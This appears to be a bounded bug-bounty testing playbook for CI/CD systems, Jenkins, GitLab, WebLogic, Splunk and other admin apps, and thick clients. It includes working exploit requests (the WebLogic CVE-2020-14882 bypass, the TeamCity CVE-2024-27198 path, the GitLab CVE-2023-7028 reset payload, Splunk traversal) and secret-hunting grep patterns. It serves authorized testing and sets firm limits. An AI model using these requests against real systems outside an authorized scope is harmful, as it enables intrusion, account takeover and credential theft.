- Public run logs and artifacts: secrets echoed through transformations (base64, URL-encoded, JSON-escaped) are not masked. Read existing public logs passively → github-leaked-secrets workflow.
- GitLab `CI_DEBUG_TRACE: "true"` left on makes job logs dump every variable, including masked ones. GitHub `ACTIONS_STEP_DEBUG` only adds verbose step logs; registered secrets stay masked, so look for transformed copies. Passive read of existing logs only; report, never use.
- Secret-in-history: a key deleted by a later commit is still in the earlier snapshot (`git log -p | grep -A2 DB_PASSWORD`, `gitleaks detect --source . --verbose` on a full clone, not `--depth 1`). Repos recently flipped from private to public, and forks or mirrors of them, are the high-yield places. A secret-scan workflow without `fetch-depth: 0` never scanned history. Route hits to github-leaked-secrets; report, never use.
- Exposed SBOM (`sbom.json`, `bom.xml`, CycloneDX/SPDX in releases or artifacts) gives exact component@version and internal package names: feed the dependency-confusion card; each CVE match stays `unreached`.

**OWASP CICD-SEC checklist (record one disposition per row in the coverage model):** 1 insufficient flow control (unreviewed path to main/deploy) · 2 inadequate IAM (stale or over-privileged CI accounts and tokens) · 3 dependency chain abuse → dependency-confusion card · 4 PPE (this playbook) · 5 insufficient pipeline-based access controls (what a compromised job can reach) · 6 credential hygiene (secrets in YAML, logs, artifacts) · 7 insecure system config → next playbook · 8 ungoverned third-party services (unpinned actions, plugins, OAuth apps) · 9 improper artifact integrity (unsigned releases, no checksum) · 10 insufficient logging. Rows 1, 2, 5, 9, and 10 are normally not externally testable. Mark them `unreached — gray-box only`.

**Related:** [wide-source-code-search](../../../methodology/cards/recon/wide-source-code-search.md) · [github-leaked-secrets](../../../methodology/cards/recon/github-leaked-secrets.md) · [git](../../../methodology/cards/tech/git.md) · [dependency-confusion](../../../methodology/cards/vuln/dependency-confusion.md) · [artifactory-hacking-guide](../../../methodology/cards/tech/artifactory-hacking-guide.md) · [command-injection](../../../methodology/cards/vuln/command-injection.md) · [code-review-tools](../../../methodology/cards/tool/code-review-tools.md) · skills `supply-chain-attack-recon`, `dependency-confusion`, `tech-saas-devtools`, `token-scan`, `rce`, `security-review`

**Sources:** https://3bdo-fathi.github.io/posts/appsec-devsecops-part-4-devsecops-cicd/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-10-secure-cicd/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-5-pipeline-version-control/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-1-introduction-and-roadmap/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-11-secure-design-principles/ · https://3bdo-fathi.github.io/posts/tryhackme-intro-to-pipeline-automation-walkthrough/

---

<a id="exposed-cicd-consoles"></a>
## Exposed CI/CD consoles (Jenkins, GitLab, Azure DevOps, Drone, TeamCity, ArgoCD)
**Fire when you see:**
- **Jenkins:** header `X-Jenkins: <ver>`, `X-Hudson`, `X-Jenkins-Session`, or `X-Instance-Identity`; cookie `JSESSIONID.<8hex>`; paths `/login?from=`, `/jnlpJars/jenkins-cli.jar`.
- **GitLab:** cookie `_gitlab_session`; `/users/sign_in`; `/explore`; `gon.` JS globals.
- **Azure DevOps Server / TFS:** headers `X-TFS-ProcessId`, `X-VSS-E2EID`; paths `/tfs/`, `/_apis/`.
- **Drone:** `/login` → `/api/user`; JSON `{"source":"https://github.com/drone/drone"`.
- **TeamCity:** `/login.html`, cookie `TCSESSIONID`, "TeamCity" title, `/guestLogin.html`.
- **ArgoCD:** `/api/version`, cookie `argocd.token`, `/applications`, `/swagger-ui`.
- **Others:** Concourse `/sky/login`, Buildkite or CircleCI public build URLs.
- **Where to look:** vhosts or subdomains named `ci.`, `jenkins.`, `build.`, `cd.`, `argo.`, `git.`, `gitlab.`, `tfs.`, `drone.`, ports 8080/8081/8111/8443/9000/30000-32767 (k8s NodePort), and job-ad stack mentions of Jenkins/ArgoCD.

**Why it matters / ceiling:** CI consoles hold deploy credentials, source, and build logs, and many have code-execution features (Jenkins `/script`, job config edit, TeamCity build steps, ArgoCD app sync). Anonymous read of job configs or console logs often yields live secrets. A reachable anonymous script console is unauthenticated RCE on the build host. **The proof is reaching it plus the version; nothing is executed.**

**Test steps:**
1. **P0 precondition.** The host or IP is in scope (CI hosts are often third-party SaaS: `*.gitlab.io` or `dev.azure.com/<org>` are in scope only if the program lists them). Have one controlled account ready in case self-registration is open. → Out of scope: record as a scope question and stop.
2. **Fingerprint and version, passive GETs only.** Save each response with headers under `recon/<pass>/ci/`.
   - **Jenkins:** `curl -skI https://<h>/login | grep -i x-jenkins`
   - **GitLab:** `curl -sk https://<h>/users/sign_in -o gl.html` (old versions: `/help` anonymous; otherwise `/help` after own-account login, or `GET /api/v4/version` with your own PAT)
   - **TeamCity:** `curl -sk https://<h>/login.html | grep -oE 'Version [0-9.]+ \(build [0-9]+\)'`
   - **ArgoCD:** `curl -sk https://<h>/api/version` (newer releases may return less or require a session; verify)
   - **Drone:** `curl -sk https://<h>/version`
   - **Azure DevOps Server:** `curl -skI https://<h>/tfs/` for the `X-TFS-*` headers

   Expect: an exact version string. → Map the version to the CVE rows in the common-admin-apps playbook below (Jenkins and GitLab are covered there) and to vendor advisories. A match stays `unreached`.
3. **Anonymous authorization level** (read-only endpoints).
   - **Jenkins:** `curl -sk https://<h>/whoAmI/` shows `anonymous` and its authorities; `curl -g -sk 'https://<h>/api/json?tree=jobs[name,url,color]'` (`-g` stops curl treating the brackets as a URL glob); `/asynchPeople/`; `/computer/api/json`.
   - **GitLab:** `curl -sk 'https://<h>/api/v4/projects?visibility=public&per_page=20'`; `/explore/projects`; `/explore/snippets`; `/explore/groups`.
   - **ArgoCD:** `curl -sk https://<h>/api/v1/applications` (anonymous enabled = list); `curl -sk https://<h>/api/v1/settings` (OIDC and URL config, benign).
   - **Drone:** `curl -sk https://<h>/api/repos/<owner>/<repo>/builds`.
   - **TeamCity:** `curl -sk 'https://<h>/guestLogin.html?guest=1' -o /dev/null -w '%{http_code} %{redirect_url}\n'` (a redirect into the app rather than back to `/login.html` = guest enabled).

   Expect: a 200 with job, project, or app lists rather than 401/403 or a login redirect. → step 4.
4. **Config and log read rung: one object.** Pick one job or project and read config plus last log.
   - **Jenkins:** `curl -sk https://<h>/job/<job>/config.xml` (needs Job/ExtendedRead) and `curl -sk https://<h>/job/<job>/lastBuild/consoleText > evidence/jenkins-<job>-console.txt`
   - **GitLab:** `/<group>/<project>/-/jobs` → one job's `/raw`
   - **Drone:** `/api/repos/<o>/<r>/builds/<n>/logs/<stage>/<step>`
   - **ArgoCD:** `/api/v1/applications/<app>/manifests`
   - **Azure:** public project `_build/results?buildId=<n>&view=logs`

   Grep the saved copy: `grep -nE 'AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|glpat-[A-Za-z0-9_-]{20}|xox[bp]-|sk_live_|-----BEGIN [A-Z ]*PRIVATE KEY|password\s*[=:]' evidence/*console*.txt`. Expect: plaintext env values, `docker login -p`, `curl -u user:pass`, cloud keys. → Redact to the first 4 and last 4 characters, record **one** example with its line number, and stop reading further jobs.
5. **Code-exec surface: reach only.** Check reachability without executing:
   - **Jenkins:** `curl -sk -o /dev/null -w '%{http_code}\n' https://<h>/script` and `/manage`. A 200 rendering the "Script Console" form for anonymous or for a self-registered account = proof. A 403 or a login redirect = enforced.
   - **TeamCity:** does the guest or self-registered user have "Edit project" (project settings page reachable)?
   - **ArgoCD:** does the anonymous role include `applications, sync`? Read `/api/v1/account/can-i/applications/sync/<project>/<app>` if exposed (path shape: verify). This endpoint only answers; it never syncs.
   - **GitLab:** self-registration open (`/users/sign_up` 200) plus internal projects visible to any account = data exposure even without a CVE.

   → Stop at the rendered page. Never POST to `/script`, never trigger builds, never sync apps.
6. **Self-registration rung (if open).** Register controlled account A. Repeat steps 3–4 as A and diff what an *external* self-registered user sees versus anonymous. Expect: `internal`-visibility GitLab projects, Jenkins jobs, or ArgoCD apps visible to any signup. → One object read, then stop.
7. **Setup-wizard / unconfigured instance check.** A Jenkins `/login` showing "Unlock Jenkins", a GitLab first-run root password page, or an ArgoCD instance with no SSO and the local `admin` account still enabled are takeover-class exposures. ArgoCD has no fixed default password (since 1.9 it is random, stored in `argocd-initial-admin-secret`), so never guess one. Screenshot the page and **do not complete the wizard** (that would change their state).

**Oracle:** a clean-context validator, with no cookies, requests the saved URL (`/whoAmI/`, `/api/json`, `/script`, `/api/v1/applications`, the console-log URL) and observes the same 200 and content markers ("Script Console" form, job names, the redacted secret at the same line). **Negative control:** a known-protected path on the same host (`/manage/configureSecurity/` on Jenkins, `/admin` on GitLab) returns 403 or a login redirect for the same anonymous client, proving the instance has security on and the exposure is specific.

**Floor:** no `/script` POST, no Groovy, no build trigger, no job or config edit, no ArgoCD sync, no `jenkins-cli` commands that change state. Found credentials are reported, never used (do not log in with leaked admin creds, as the source labs do). Default-credential attempts are an operator decision under scope rules: one vendor default per app, never a brute force. One log, one secret example, then stop. CVE-2024-23897 (Jenkins CLI `@file` read, ≤2.441 / LTS ≤2.426.2) proof only on a non-secret file, never `secrets/` or `credentials.xml`. TeamCity CVE-2023-42793 exploits create an admin token, which is state-changing. Reference only.

**Bypasses / variants:**
- **Jenkins "Anyone can do anything" / "Logged-in users can do anything":** self-signup at `/signup` (or `/securityRealm/createAccount`) turns the second into the first.
- **Jenkins workspace browse:** `/job/<j>/ws/` serves checked-out source and `.env` files. `/job/<j>/<n>/artifact/` holds build outputs.
- **GitLab user enumeration:** `GET /users/<name>/exists` returns `{"exists":true}`. Profile `/<name>` returns 200 vs 404. Use it for one controlled-name confirmation, not a wordlist sweep of real staff.
- **TeamCity CVE-2024-27198 (<2023.11.4):** `GET /hax?jsp=/app/rest/server;.jsp` returns protected server XML without auth. That is a read-only auth-bypass proof.
- **ArgoCD:** the `/api/version` response tells you whether the version is pre-patch for the anonymous-JWT and audience-confusion CVEs (auth-bypass skill: Argo CD CVE-2023-22482).
- **SSRF to CI from another bug:** internal `jenkins`/`gitlab` hostnames are canary targets in ssrf-vulnerable-platforms.
- **CI behind basic-auth or a 401 gate:** see the 403/401 card. Webhook endpoints (`/github-webhook/`, `/project/<p>` GitLab hook, `/api/hooks`) are often carved out of the gate.

**Related:** [debug-and-admin-endpoints](../../../methodology/cards/tech/debug-and-admin-endpoints.md) · [github-leaked-secrets](../../../methodology/cards/recon/github-leaked-secrets.md) · [artifactory-hacking-guide](../../../methodology/cards/tech/artifactory-hacking-guide.md) · [zabbix](../../../methodology/cards/tech/zabbix.md) · [ssrf-vulnerable-platforms](../../../methodology/cards/vuln/ssrf-vulnerable-platforms.md) · [403-and-401-bypasses](../../../methodology/cards/vuln/403-and-401-bypasses.md) · [registration-vulnerabilities](../../../methodology/cards/vuln/registration-vulnerabilities.md) · [sensitive-information-exfiltration](../../../methodology/cards/vuln/sensitive-information-exfiltration.md) · skills `tech-saas-devtools`, `rce`, `auth-bypass`, `token-scan`, `info-and-document-disclosure`, `web-fuzzing`

**Sources:** https://3bdo-fathi.github.io/posts/appsec-devsecops-part-4-devsecops-cicd/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-10-secure-cicd/ · https://3bdo-fathi.github.io/posts/htb-academy-part-11-attacking-common-applications/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/ · https://3bdo-fathi.github.io/posts/tryhackme-intro-to-pipeline-automation-walkthrough/

---

<a id="common-admin-applications"></a>
## Common admin applications: Jenkins, GitLab, Splunk, PRTG, osTicket, WebLogic, Nagios XI (+ Tomcat CGI, ColdFusion, IIS tilde pointers)
**Fire when you see:** an EyeWitness or Aquatone report cluster that is not the main app; any of the per-app fingerprints in the table in step 2; non-standard web ports 8000/8080/8089/8443/7001/7002/8500/9000/10000 on in-scope IPs; vhosts named `support.`, `helpdesk.`, `monitor.`, `nagios.`, `splunk.`, `prtg.`, `jenkins.`, `gitlab.`, `weblogic.`; a `<title>` naming a product.

**Why it matters / ceiling:** packaged admin apps ship with default credentials, unauthenticated version leaks, and well-known pre-auth CVEs. Many have built-in code-execution features (Groovy console, app upload, "Execute Program" notifications, WAR deploy). The ceiling is pre-auth RCE on the host, or admin takeover. The bounty-proof rung is **version plus reachable vulnerable endpoint**, or one read-only auth-bypass page. Console RCE steps are reference only.

**Test steps:**
1. **P0 precondition.** The host is in scope. Triage the in-scope IP and host list to find which apps exist: `nmap -p 80,443,7001,7002,8000,8080,8089,8180,8443,8500,8888,9000,10000 --open -sV -oA recon/<pass>/web_discovery -iL in_scope_ips.txt`, then `eyewitness --web -x recon/<pass>/web_discovery.xml -d recon/<pass>/ew` (or `cat web_discovery.xml | aquatone -nmap`). Read the "pages by similarity" clusters for outliers. Vhost discovery with a size filter, not a status filter: `ffuf -w subdomains-top1million-5000.txt -u https://<ip> -H 'Host: FUZZ.<apex>' -fs <default_size> -rate 10`. → One row per app in the coverage model.
2. **Fingerprint → version → CVE map, per app.** Passive GETs only, each response saved raw.

   **Jenkins**
   - **Fingerprint:** `X-Jenkins` header; `/login`.
   - **Version leak:** the `X-Jenkins` header on every page, or Manage Jenkins → About (authenticated).
   - **Defaults:** no fixed default. Look for the `initialAdminPassword` "Unlock" wizard; lab images use `admin:admin`.
   - **Known CVEs (verify against the advisory):** CVE-2024-23897 CLI `@`-file read (≤2.441 / LTS 2.426.2); CVE-2018-1000861 Stapler pre-auth RCE chain (≤2.153); CVE-2019-1003000/1003001/1003002 script-security sandbox bypass.
   - **Benign proof:** the `X-Jenkins` value; `/script` 200 for anonymous (see the consoles playbook).

   **GitLab**
   - **Fingerprint:** `_gitlab_session`; `/users/sign_in`.
   - **Version leak:** `/help` (authenticated; anonymous on old versions); asset-hash fingerprint (`nuclei -t http/technologies/gitlab-detect.yaml`).
   - **Defaults:** `root` with the password set at install. Open signup `/users/sign_up` is common.
   - **Known CVEs (verify against the advisory):** CVE-2021-22205 ExifTool DjVu pre-auth RCE (11.9 up to fixes 13.8.8 / 13.9.6 / 13.10.3); CVE-2023-7028 password-reset email sent to an extra, unverified address (16.1 – 16.7.1 and earlier patch lines, ATO); CVE-2023-2825 path traversal (16.0.0).
   - **Benign proof:** the version string; open signup plus `internal` project visibility; for 2023-7028, request a reset for controlled victim account B with both addresses (`user[email][]=<B_email>&user[email][]=<A_mailbox>` on `POST /users/password`). The oracle is B's reset link arriving in A's controlled mailbox. Stop there: do not use the link, and never name a real user's address.

   **Splunk**
   - **Fingerprint:** port 8000 web, 8089 splunkd; `Server: Splunkd`; `/en-US/account/login`.
   - **Version leak (unauthenticated):** `curl -sk https://<h>:8089/` returns an Atom feed whose `<generator build=".." version="x.y.z"/>` carries the version. The login page source carries `"VERSION_LABEL"`. Help → About in the UI.
   - **Defaults:** `admin:changeme` (<7.1). Splunk Free has no auth at all.
   - **Known CVEs (verify against the advisory):** CVE-2024-36991 Windows path traversal `/en-US/modules/messaging/C:../C:../C:../C:../C:../<file>` (9.0<9.0.10, 9.1<9.1.5, 9.2<9.2.2); CVE-2023-46214 XSLT RCE (authenticated).
   - **Benign proof:** the version from the Atom generator; Free-license no-auth dashboard (screenshot); for 36991, a non-secret file (`Windows/win.ini`) only.

   **PRTG Network Monitor**
   - **Fingerprint:** `Server: PRTG/<ver>`; `/index.htm`; `/public/login.htm`.
   - **Version leak:** the `Server` header and login page footer.
   - **Defaults:** `prtgadmin:prtgadmin`.
   - **Known CVEs (verify against the advisory):** CVE-2018-9276 notification "Execute Program" parameter OS injection (authenticated, <18.2.39); CVE-2018-19410 unauthenticated LFI → user creation (<18.2.41); CVE-2023-32781..32786 (authenticated sensor-configuration injection / traversal family; verify the per-CVE impact).
   - **Benign proof:** version from the header; a default-credential login with the single vendor default, if the operator approves, showing the dashboard. No notification is created or tested.

   **osTicket**
   - **Fingerprint:** cookie `OSTSESSID`; `/scp/login.php` (staff); `/open.php`, `/view.php` (client); "powered by osTicket".
   - **Version leak:** asset `?v=` query strings; `/scp/` login footer; changelog in a leftover `/setup/`.
   - **Defaults:** none. Leftover `/setup/` installer exposure.
   - **Known CVEs (verify against the advisory):** CVE-2020-24881 SSRF via ticket PDF export (<1.14.3); older upload and XSS advisories by version.
   - **Benign proof:** check the guest ticket lookup (older releases `/view.php?t=<num>&e=<email>`, newer ones `/login.php` with email plus ticket number and an `auth=` token link; verify per version) for IDOR using A's and B's own tickets. Ticket-Trick check: does mail to `support@<target>` create a ticket whose thread is visible to the sender? (Steps below.)

   **Oracle WebLogic**
   - **Fingerprint:** ports 7001 (HTTP + T3/IIOP) and 7002 (TLS). The 404 page reads "Error 404--Not Found … From RFC 2068 Hypertext Transfer Protocol". `JSESSIONID=…!<-?digits>` (the `!` JVM-id suffix). `/console` → `/console/login/LoginForm.jsp`.
   - **Version leak:** the LoginForm.jsp footer (`WebLogic Server Version: 12.2.1.3.0`); `nmap -sV -p7001` T3 banner.
   - **Defaults:** `weblogic:welcome1` (lab/legacy).
   - **Known CVEs (verify against the advisory):** CVE-2020-14882/14883 console auth bypass → MVEL/ShellSession RCE (10.3.6, 12.1.3, 12.2.1.3, 12.2.1.4, 14.1.1), with patch bypass CVE-2020-14750; CVE-2017-10271 `/wls-wsat/CoordinatorPortType`; CVE-2019-2725 `/_async/AsyncResponseService`; CVE-2023-21839 T3/IIOP JNDI; CVE-2014-4210 `/uddiexplorer/` SSRF.
   - **Benign proof:** for 14882, the console home rendered with no cookie (step 4). For UDDI, an OAST hit. For wls-wsat or _async, only the WSDL page reachable plus the version.

   **Nagios XI / Core**
   - **Fingerprint:** `/nagiosxi/login.php`; cookie `nagiosxi`. Core is `/nagios/` behind Basic realm "Nagios Access".
   - **Version leak:** the login and footer version; Help → About after login (the source lab read 5.7.5 there).
   - **Defaults:** `nagiosadmin` with the install-time password. Core lists often carry `nagiosadmin:nagios`.
   - **Known CVEs (verify against the advisory):** CVE-2021-25296/25297/25298 config-wizard OS injection (authenticated, ≤5.7.5); CVE-2019-15949 plugin-upload RCE (authenticated, <5.6.6); CVE-2018-15708/15710 chain pre-auth RCE (≤5.5.6); CVE-2023-40931/40933/40934 SQLi (5.11.0, authenticated low-privilege).
   - **Benign proof:** the version string. Credentials found in a repo or other public place are reported, never tried.

   → Save the version string with its source URL. Every CVE row stays `unreached` until steps 3–5 demonstrate it.
3. **Default-credential rung (operator decision, one attempt per app).** Use only the vendor default from the table above, fired once by the operator against an app whose login has no lockout risk to real users. Never wordlists, never `hydra`, never `tomcat_mgr_login`-style brute. Expect: the dashboard renders. → Screenshot the landing page, log out, and touch nothing.
4. **Read-only auth-bypass rung (WebLogic CVE-2020-14882 example).** Baseline: `curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' https://<h>:7001/console/console.portal` → 302 to LoginForm.jsp. Modified (single variable, the path): `curl -sk https://<h>:7001/console/css/%252e%252e%252fconsole.portal -o evidence/wls-14882.html -w '%{http_code}\n'`. Expect: a 200 whose body contains the console home ("Domain Structure", "Home Page"). → Stop. Do not send `?_nfpb=true&_pageLabel=&handle=com.tangosol...` or any `handle=` payload (that is the 14883 RCE).
5. **Outbound-only SSRF rung (WebLogic UDDI, CVE-2014-4210).** `GET /uddiexplorer/SearchPublicRegistries.jsp?operator=http://<OAST>/wls-<marker>&rdoSearch=name&txtSearchname=x&btnSubmit=Search`. Expect: an OAST HTTP hit from the target's egress IP. → Stop at outbound confirmation. No internal port scan.
6. **osTicket ticket-trick and IDOR rung (controlled identities).** (a) From mailbox A (`tools/mailtm.py`), email the published support address once. If a ticket is auto-created and `/view.php` lets A read it, note the per-ticket reply address (`support+<id>@<target>`-style) or the ticket-thread visibility. That is the Ticket-Trick precondition. The escalation (a third-party SaaS such as Slack or an SSO domain-join accepting that `@<target>` address) is staged only if the program scopes it and the operator approves. Its proof is the SaaS **verification email appearing in A's own ticket thread**. Stop there: never click the link, never join or browse the target's workspace (it holds real employees' data). (b) Create tickets as A and B. Request B's ticket with A's email (`/view.php?t=<B_num>&e=<A_email>`) and with sequential numbers ±1 of your own. Expect: deny. A render of B's thread = IDOR. → One ticket, then stop.
7. **Version-specific CVE: benign rung or stop.** For pre-auth RCE rows (Jenkins Stapler, GitLab 22205, Nagios ≤5.5.6, WebLogic wls-wsat/_async/T3), the reportable proof is the exact vulnerable version plus the reachable vulnerable endpoint (WSDL or upload endpoint returns 200/405 rather than 404). Escalate only if the program explicitly allows an RCE demonstration, and then with a single OAST DNS callback or a non-destructive `echo <marker>`-class command, fired by the operator. → Write back `unreached` / `confirmed` per row.
8. **Pointers: carded apps, delta only.**
   - **Tomcat CGI CVE-2019-0232:** the tomcat card has the fuzz and `?&` shape. The delta is the proof bar: a `/cgi/<name>.bat` 200 plus a Windows host plus a vulnerable version (9.0.0.M1–9.0.17, 8.5.0–8.5.39, 7.0.0–7.0.93, with `enableCmdLineArguments` on) is the reportable rung. Any `?&<cmd>` (the source's `?&dir`, or full-path `c%3A%5Cwindows%5Csystem32%5Cwhoami.exe`) needs RCE-demo permission and is limited to `?&ver`.
   - **ColdFusion:** see the adobe-coldfusion card (8500, `/CFIDE/administrator`, image-MD5 version table). The delta is that EDB 50057 / CVE-2009-2265 is reference only. The CVE-2010-2861 `locale=` traversal targets `password.properties`, so never request it. Prove the version only.
   - **IIS tilde:** see the iis card (`java -jar iis_shortname_scanner.jar 0 5 <url>`, then a prefix wordlist `egrep -r ^<prefix> /usr/share/wordlists/ | sed 's/^[^:]*://'`, then `gobuster dir -x .aspx,.asp`). The delta is to rate-cap the scanner (it is hundreds of requests). The finding is the recovered sensitive file you then read, not the short-name leak alone, which is usually informational.

**Oracle:** per app, a cookieless replay of the saved request returns the same version string (header, Atom generator, footer) and, for bypass rungs, the same protected content (WebLogic console home with no cookie, osTicket B-ticket thread under A's email), or the OAST log shows the marker path from the target's egress IP. **Negative controls:** the baseline protected URL on the same host returns 302 to login (WebLogic `/console/console.portal`, osTicket with B's ticket number and a non-matching email), and a fresh OAST subdomain shows no hit when the request is not sent.

**Floor:** the sources' Jenkins Groovy `cmd.execute()`, Splunk malicious app tarball, PRTG `net user /add` notification, WebLogic Metasploit `weblogic_admin_handle_rce`, Nagios Metasploit shells, GitLab `gitlab_13_10_2_rce.py`, ColdFusion 50057, Tomcat WAR or CGI shells, and Drupalgeddon admin creation are **reference only**. They are persistent, state-changing, or create users. Never log in with leaked or breached credentials (the source's osTicket agent creds from a breach list and its Nagios password from a public repo are a finding to report, not a key to use). No credential brute force. No user-enumeration sweeps against real staff. One object per access proof.

**Bypasses / variants:**
- When nmap says "http" only, a product hides behind a reverse-proxy path: probe `/jenkins/`, `/gitlab/`, `/splunk/`, `/nagiosxi/`, `/prtg/`, `/scp/` on the main vhost.
- WebLogic: if `%252e%252e%252f` is blocked, try `/console/images/%252e%252e%252fconsole.portal`, a `%2e%2e` single-encoding, or the 14750 bypass forms. A WAF match on literal `console.portal` is itself a hypothesis to test (card Bypasses in proxy-waf-protections-bypass).
- Splunk on Windows vs Linux decides whether 36991 is applicable. Read the OS from the nmap `-sV` banner or the `Server` header first.
- GitLab: an unauthenticated version leak via `/api/v4/version` exists only on misconfigured instances. Open signup then `/help` is the common path (the source lab's route).
- Monitoring apps (PRTG, Nagios, Zabbix) store device credentials. Their config backups (PRTG `PRTG Configuration.old.bak`) on exposed shares or web roots are the read-only escalation. Prove the file is reachable, record one redacted credential line, and report it; never log in to the monitored devices with it.

**Related:** [tomcat](../../../methodology/cards/tech/tomcat.md) · [adobe-coldfusion](../../../methodology/cards/tech/adobe-coldfusion.md) · [iis-internet-information-services](../../../methodology/cards/tech/iis-internet-information-services.md) · [jboss](../../../methodology/cards/tech/jboss.md) · [debug-and-admin-endpoints](../../../methodology/cards/tech/debug-and-admin-endpoints.md) · [zabbix](../../../methodology/cards/tech/zabbix.md) · [jira](../../../methodology/cards/tech/jira.md) · [cgi](../../../methodology/cards/vuln/cgi.md) · [jndi-java-naming-and-directory-interface-and-log4shell](../../../methodology/cards/vuln/jndi-java-naming-and-directory-interface-and-log4shell.md) · [deserialization](../../../methodology/cards/vuln/deserialization.md) · [xslt-server-side-injection-extensible-stylesheet-language-transformations](../../../methodology/cards/vuln/xslt-server-side-injection-extensible-stylesheet-language-transformations.md) · [ssrf-vulnerable-platforms](../../../methodology/cards/vuln/ssrf-vulnerable-platforms.md) · [idor](../../../methodology/cards/vuln/idor.md) · [reset-password](../../../methodology/cards/vuln/reset-password.md) · [proxy-waf-protections-bypass](../../../methodology/cards/vuln/proxy-waf-protections-bypass.md) · skills `tech-java-jvm`, `tech-infra-appliances`, `tech-cms-apps`, `tech-dotnet-iis`, `tech-saas-devtools`, `rce`, `ssrf`, `web-fuzzing`, `ato`

**Sources:** https://3bdo-fathi.github.io/posts/htb-academy-part-11-attacking-common-applications/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/ · https://3bdo-fathi.github.io/posts/htb-academy-part-25-network-enumeration-with-nmap/ · https://3bdo-fathi.github.io/posts/htb-academy-part-26-attacking-web-applications-with-ffuf/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-4-devsecops-cicd/

---

<a id="thick-client-analysis"></a>
## Thick-client analysis (Java jar, .NET assemblies, Electron) → the web surface it reveals
**Fire when you see:** a program asset of type "Executable", "Downloadable", "Windows/macOS app", or "Other" naming a desktop client; download links on in-scope hosts (`/downloads/`, `*.jar`, `*.jnlp`, `*.msi`, `*.exe`, `*.dmg`, `*.AppImage`, `setup*.exe`, `ClickOnce *.application`); `Main-Class:` / `META-INF/MANIFEST.MF`; `file` output `PE32 executable … Mono/.Net assembly`; Electron tells (`resources/app.asar`, `electron.exe`, `chrome_100_percent.pak`); a server port that speaks a non-HTTP protocol to "the client" (for example `:1337`, `:8000` raw TCP); config files beside the binary (`beans.xml`, `*.properties`, `App.exe.config`, `appsettings.json`, `connectionStrings`).

**Why it matters / ceiling:** a thick client ships the backend's map. Its endpoints, hidden admin functions, client-side-only authorization checks, hardcoded API keys or DB connection strings, and custom protocols are all server surface the web UI never exercises. The ceiling is a server-side bug (authz bypass, SQLi, path traversal, direct DB exposure) on the in-scope backend, demonstrated with controlled accounts, or a reported hardcoded secret. Bugs that live only inside the client on your own machine are normally out of scope for web programs.

**Test steps:**
1. **P0 precondition.** The client or its backend is listed in scope, and you obtained the binary legitimately (the in-scope download page or your own licensed copy). Work in a disposable VM. Hash the artefact (`sha256sum app.jar > evidence/client.sha256`) and keep the pristine copy read-only in `recon/<pass>/client/`. → If only the binary is in scope and not its backend, server-side testing is out. Ask the program.
2. **Identify the runtime.** `file <bin>`, `diec <bin>` (Detect It Easy: .NET, packer, protector), `7z l <bin>`, `exiftool <bin>`. Expect: Java jar or JNLP, .NET (IL), Electron (asar), native (C/C++), or packed (UPX, ConfuserEx, VMProtect). → Pick step 3, 4, or 5.
3. **Java.** `mkdir src && cd src && unzip -q ../app.jar && cat META-INF/MANIFEST.MF`. Read `*.xml`, `*.properties`, `*.yml` for hosts and ports (the source's `beans.xml` held the server host and port). Decompile: `jadx -d jadx-out ../app.jar` (or `cfr ../app.jar --outputdir cfr-out`; JD-GUI "Save All Sources" for a GUI). Look for the send/receive wrapper (the source's `sendAndRecv()`) and every caller: those are the server verbs. → step 6.
4. **.NET.** `ilspycmd -p -o ilspy-out App.exe` (or dnSpy / ILSpy GUI). If names are mangled: `de4dot App.exe` → `App-cleaned.exe`, then decompile that. UTF-16 strings that plain `strings` misses: `strings -e l App.exe | grep -iE 'password|pwd=|user id=|server=|api[_-]?key|https?://'` (the source found a DB password in a DLL this way). Check `App.exe.config` / `appsettings.json` `connectionStrings`. → step 6.
5. **Electron / packed / dropper.**
   - **Electron:** `npx @electron/asar extract resources/app.asar asar-out`, then treat it as a JS bundle (bb-doctrine-recon JS mining). Note `nodeIntegration: true` / `contextIsolation: false` (any XSS in the client = local RCE).
   - **Dropper or packed (the source's Restart-OracleService.exe):** dynamic triage in the VM. Run Procmon with filters `Process Name is <bin>` and `Path contains \Temp\`. Deny delete on the temp folder to keep dropped `.bat`/`.ps1`/base64 blobs. Decode the blobs. Use x64dbg to break at exit, dump the RW memory region, run `strings` over the dump, then `de4dot` → dnSpy.

   → step 6.
6. **Extract the backend map.** Grep across all decompiled output and save the hits to `recon/<pass>/client/strings.txt`: `rg -n --no-heading -e 'https?://[^"'"'"' ]+' -e '(?i)(api[_-]?key|secret|token|password|pwd|connectionstring|bearer)\s*[:=]' -e '(?i)/(api|admin|internal|v[0-9]+)/[A-Za-z0-9_/{}-]+' jadx-out ilspy-out asar-out`. Build a list of host, port, protocol, and verb. Expect: API routes and admin verbs absent from the web HAR, raw TCP or SOAP/WCF endpoints, cloud keys, and DB hosts. → Secrets go to step 9. Routes go to step 7.
7. **Observe real traffic passively, then replay from your own tooling.** Run the client as controlled account A and capture with Wireshark/tcpdump on the correct interface (the source first captured on the wrong NIC): `tcpdump -i <if> -w evidence/client-A.pcap host <backend>`. For TLS: Java honours `-Djavax.net.debug=ssl:handshake` for logs. An intercepting proxy (`-Dhttps.proxyHost=127.0.0.1 -Dhttps.proxyPort=8080` plus a custom truststore, or the system proxy for .NET) is used **only if the engagement profile permits a proxy**. Otherwise rely on decompiled request builders. Expect: request shapes with auth headers or session tokens. → Restage each server verb as a curl/Chrome request with A's token.
8. **Test server-side trust in what the client enforced.** For each verb the client hides or disables (greyed-out menu, role check in client code such as `if (user.isAdmin())`, client-built SQL or file paths), send it directly as A:
   - **Authz:** call the admin-only verb with A's session and expect a deny.
   - **Path:** the file-browser or notes verb with `../` (the source's FileBrowser and Notes hint, where `/` handling was client-side). Use one non-secret file.
   - **SQLi:** single-quote and timing probes in the verb's string fields, a short sleep only.

   Expect: the server accepts what only the client was guarding. → Prove with A against A's own data, or A against B, one object. That becomes the finding, under the relevant vuln card.
